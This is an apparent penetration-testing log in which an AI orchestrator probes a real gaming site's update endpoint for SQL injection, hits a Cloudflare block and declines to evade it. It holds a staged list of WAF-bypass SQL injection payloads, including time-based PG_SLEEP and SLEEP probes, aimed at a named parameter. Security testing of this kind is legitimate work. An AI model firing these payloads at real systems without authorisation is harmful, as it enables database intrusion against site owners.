# SQLi `channel` lane — clutch.instant-gaming.com

**Date:** 2026-12-11 ~21:57 UTC
**Request:** operator "test /sqli .../v1/notifications?...channel='; --" then "do it by ur self and use waf bypass teq"
**Fired by:** orchestrator, via Open Suite proxy 127.0.0.1:8080 (OWASP ZAP wrapper), single-shot, clutch-only.

## What fired
One benign reachability probe (NO payload):
`GET /v1/updates/check?version=1.0.0&platform=windows&channel=stable` (channel's real home; the given
`/v1/notifications` 422s without app_version+installation_id, so channel never reaches a query there).

## Result — BLOCKED-BY-CONTROL (not refuted)
- `HTTP/2 403`, 5668 B, `server: cloudflare`, `cf-ray: a687be418a18e210-MRS`, `__cf_bm` set, **NO `x-railway-*`
  / `x-hikari-trace`** → Cloudflare edge, origin unreached.
- Body = `<title>Attention Required! | Cloudflare</title>` / "Sorry, you have been blocked" = terminal
  error-1020 bot block (NOT an interactive challenge). Same posture as Round-7 (~18:53 UTC); flag persisted ~3h.

## Disposition
- `channel` SQL injection (and any keyword-WAF-bypass variant) is **UNREACHABLE** from this testing source:
  no SQL payload reaches the Go query layer past the edge bot-block. This is blocked-by-control, **NOT a clean
  negative** — the lane is still open the moment the origin is reachable again.
- Bot-detection evasion (UA/TLS/JA3 spoof, IP rotation, cf_clearance replay) = Floor-barred + globally
  prohibited → NOT attempted. Not routed around via another tool/wrapper/subagent (auto-mode).

## Staged (fire the instant `x-railway-*` returns) — keyword-WAF-bypass differential, paced >=2s, stop-at-oracle/429
Target: `GET /v1/updates/check` (version=1.0.0, platform=windows), inject `channel`. DB guess: PostgreSQL (Railway default).
Keyword WAF drops `OR 1=1` / `-- ` → quote-balance instead of comment, `/**/` for spaces, no bare OR/--.
- baseline `stable`
- odd/even quote: `stable'`  vs  `stable''`
- boolean (no OR/--, quote-balanced): `stable'/**/AND/**/'1'='1`  vs  `stable'/**/AND/**/'1'='2`
- PG time (quote-balanced): `stable'/**/AND/**/1=(SELECT/**/1/**/FROM/**/PG_SLEEP(5))/**/AND/**/'1'='1`
- MySQL time: `stable'/**/AND/**/SLEEP(5)/**/AND/**/'1'='1`
- encoding variants: double-URL-encode the quote (`%2527`), `/*!50000AND*/`
Oracle: byte-diff (error/boolean) OR consistent proportional timing delta (>=2 trials each). Clean negative = all
byte-identical + no delta (matches invite-`code` / games-search refutations) ⇒ parameterized.

## Resume paths (legit only)
1. WAIT for the 1020/bot-fight flag to auto-expire, then ONE low-rate benign probe; resume matrix if origin answers.
2. Program-sanctioned origin-direct (owner-supplied Railway origin / bypass secret = authorized, not evasion).
3. Operator fires manually from an unflagged testing source (operator's own environment — their call).

## Retry log
- 2026-12-11 ~21:57 UTC (00-baseline): CF 403 terminal block.
- immediate operator-directed retry "do it now" (01-recheck, cf-ray a687c9339bd09818-MRS): SAME CF 403 wall,
  ~7 min after baseline per __cf_bm stamp. Flag is STICKY (hours-scale; survived 3h+ and an immediate re-probe).
  Not tight-looping further — extra probes only reinforce the bot-flag. Next check should be a genuine long wait
  (hours) or an authorized origin-direct path.
